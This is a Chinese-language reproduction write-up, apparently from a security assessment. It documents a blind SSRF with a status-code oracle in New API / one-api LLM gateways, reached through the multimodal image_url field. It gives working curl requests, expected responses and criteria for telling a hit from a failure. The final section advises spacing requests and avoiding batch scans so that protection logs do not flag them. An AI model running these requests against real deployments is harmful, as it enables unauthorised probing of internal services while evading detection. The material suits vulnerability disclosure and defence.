# New API /v1/chat/completions 多模态 image_url 服务端抓取（盲 SSRF + 状态码 oracle）

适用：New API / one-api 系 LLM 中转网关（含 rc.41 定制构建），存在 `/v1/chat/completions` 多模态入口。

## 1. 原理与调用链

请求进入 relay 后，在**计费预扣费之前**就要估算 token 数；估算多模态消息时会把 `image_url.url` 当文件下载。

```
controller/relay.go:141
  → relay/request_billing.go:49        PrepareRequestBilling
    → service/token_counter.go:187/268 EstimateRequestToken / CountRequestToken
      → service/file_service.go:164    LoadFileSource
        → service/download.go:52       DoDownloadRequest
          → ValidateSSRFProtectedFetchURL(...)        # 防护在这一层
          → SSRFProtectedHTTPClient().Get(...)        # 真实出网 GET
```

后果：
- 抓取早于 model_price / 钱包预扣费 → **quota=0 的已认证用户也能触发**（这是判据的关键，不要因为没有余额就放弃）。
- 下载失败时错误文案里带目标侧 HTTP 状态码：`failed to download file, status code: 401` → **状态码 oracle**。
- 不回显响应正文（只有错误文案），所以是**盲 SSRF**。

## 2. 前置条件（缺一不可）

| 条件 | 说明 |
|---|---|
| 有效 sk- 令牌 | `Authorization: Bearer <sk- 令牌>`，任意自建令牌即可（实测令牌 id=194，500000 配额，钱包 quota=0） |
| `"stream": true` 显式出现在 body | `common/init.go:190 GET_MEDIA_TOKEN_NOT_STREAM` 默认 false；**非流式请求不会走多模态抓取分支**，只会看到额度报错 |
| 模型在 default 分组有可用渠道 | 否则 `middleware.Distribute` 直接 503 `model_not_found`，请求根本到不了 handler（实测 `gpt-4o` 就是这种） |
| content 必须是数组结构 | `content: [{type:"text"...},{type:"image_url",image_url:{url:"..."}}]`，字符串形式不触发 |

## 3. 复现三步

统一请求头（`Origin` 建议带上，模拟前端）：

```
Host: <API_HOST>
Authorization: Bearer <sk- 令牌>
Content-Type: application/json
Origin: https://<主站域名>
```

### 步骤 0 — 基线：证明后续 500 不是鉴权/额度层拦的

```http
POST /v1/chat/completions HTTP/1.1

{"model":"<有渠道的模型>","stream":true,"max_tokens":1,
 "messages":[{"role":"user","content":"hi"}]}
```

期望：

```json
HTTP/1.1 503
{"error":{"message":"cannot reserve actual-cost billing: insufficient wallet quota (request id: ...)",
          "type":"new_api_error","code":"model_price_error"}}
```

记下这条 503 —— 带 image_url 后错误变成 500 `count_token_failed`，说明请求**越过**了额度层。

```bash
curl -sS --noproxy '*' --http1.1 -m 45 \
  -H 'Authorization: Bearer <sk- 令牌>' -H 'Content-Type: application/json' \
  -H 'Origin: https://<主站域名>' \
  -d '{"model":"<MODEL>","stream":true,"max_tokens":1,"messages":[{"role":"user","content":"hi"}]}' \
  https://<API_HOST>/v1/chat/completions
```

### 步骤 1 — 触发抓取并读状态码

```bash
curl -sS --noproxy '*' --http1.1 -m 45 \
  -H 'Authorization: Bearer <sk- 令牌>' -H 'Content-Type: application/json' \
  -H 'Origin: https://<主站域名>' \
  -d '{"model":"<MODEL>","stream":true,"max_tokens":1,
       "messages":[{"role":"user","content":[
         {"type":"text","text":"hi"},
         {"type":"image_url","image_url":{"url":"https://<API_HOST>/api/user/self"}}]}]}' \
  https://<API_HOST>/v1/chat/completions
```

实测回显（`/api/user/self` 对空 Authorization 返回 401）：

```json
HTTP/1.1 500
{"error":{"message":"error getting file type: failed to download file, status code: 401 (request id: ...)",
          "type":"new_api_error","code":"count_token_failed"}}
```

**判阳性两条同时成立**：
1. `code = count_token_failed` 且文案含 `failed to download file`;
2. 文案里的 `status code: NNN` 随目标 URL 变化 —— NNN 是**目标侧**返回码，不是你自己的请求码（你这一发永远是 500）。

用同一 URL 反复发会得到同一 NNN（可复现），换路径/换主机 NNN 会变 → 即为 oracle。

### 步骤 2 — 界定边界（防护是否生效）

```bash
# 非白名单端口
... "url":"http://127.0.0.1:8188/"
→ HTTP 500 {"code":"count_token_failed",
  "message":"error getting file type: failed to download file from http://127.0.0.1:8188/: request reject: port 8188 is not allowed"}
```

出现 `request reject: port N is not allowed` = **防护在发起连接之前生效**，不是「没触发抓取」，也不是「目标端口关闭」。别把它当失败误判成漏洞不成立。

## 4. 判据 / 常见失败原因

| 现象 | 含义 |
|---|---|
| 503 `insufficient wallet quota` / `model_price_error` | 没进抓取分支：检查是否缺 `"stream": true`、content 是否还是字符串 |
| 503 `model_not_found` | 该模型在 default 分组没有渠道，换一个前台可用的模型再试 |
| 500 `count_token_failed` + `failed to download file, status code: NNN` | **命中**，NNN 为目标侧状态码 |
| 500 `... request reject: port N is not allowed` | 防护命中：端口不在 80/443/8080/8443 白名单 |
| 500 `...request reject: ...` 含私网/回环字样 | 防护命中：`AllowPrivateIp=false`，内网/回环被拒 |
| 400 `invalid request` | content 数组结构或 `type` 字段写错 |
| 401 / 403 | 令牌无效、被禁、或 allow_ips 限制（注意：部分构建 TokenAuthReadOnly 面不校验 allow_ips） |

## 5. 影响边界（别过度定级）

- 能证明：服务端按用户可控 URL 真实出网 GET，并能拿回**目标侧 HTTP 状态码**；可用于探测「该 IP/路径是否存在」「某外部服务是否可达」。
- 不能证明：读到响应正文（错误文案只有 status code）；打穿内网（私网/回环被拒、端口白名单）。
- 适用面：所有对外开放 `/v1/chat/completions` 且未对 image_url 做二次校验的 New API/one-api 部署；如目标是自建中转站且开启了内网允许（`AllowPrivateIp=true`）或放宽端口白名单，同样手法可直指内网服务。
- 定级建议：已认证 + 仅状态码 → medium；若能放宽到私网且读回内容 → high/critical。

## 6. 操作纪律

- 单目标点测，**不要做端口批量扫描**（防护日志很容易识别）。
- 间隔 ≥6s：本轮 10 发、间隔 6s 以上，未触发 429。
- 必须 `--noproxy '*'`，否则本机代理会污染出网/回显结论；`--http1.1` 避免 h2 下的偶发干扰。
- 产物与原始响应落盘到任务目录，别把 sk- 令牌原文写进报告。
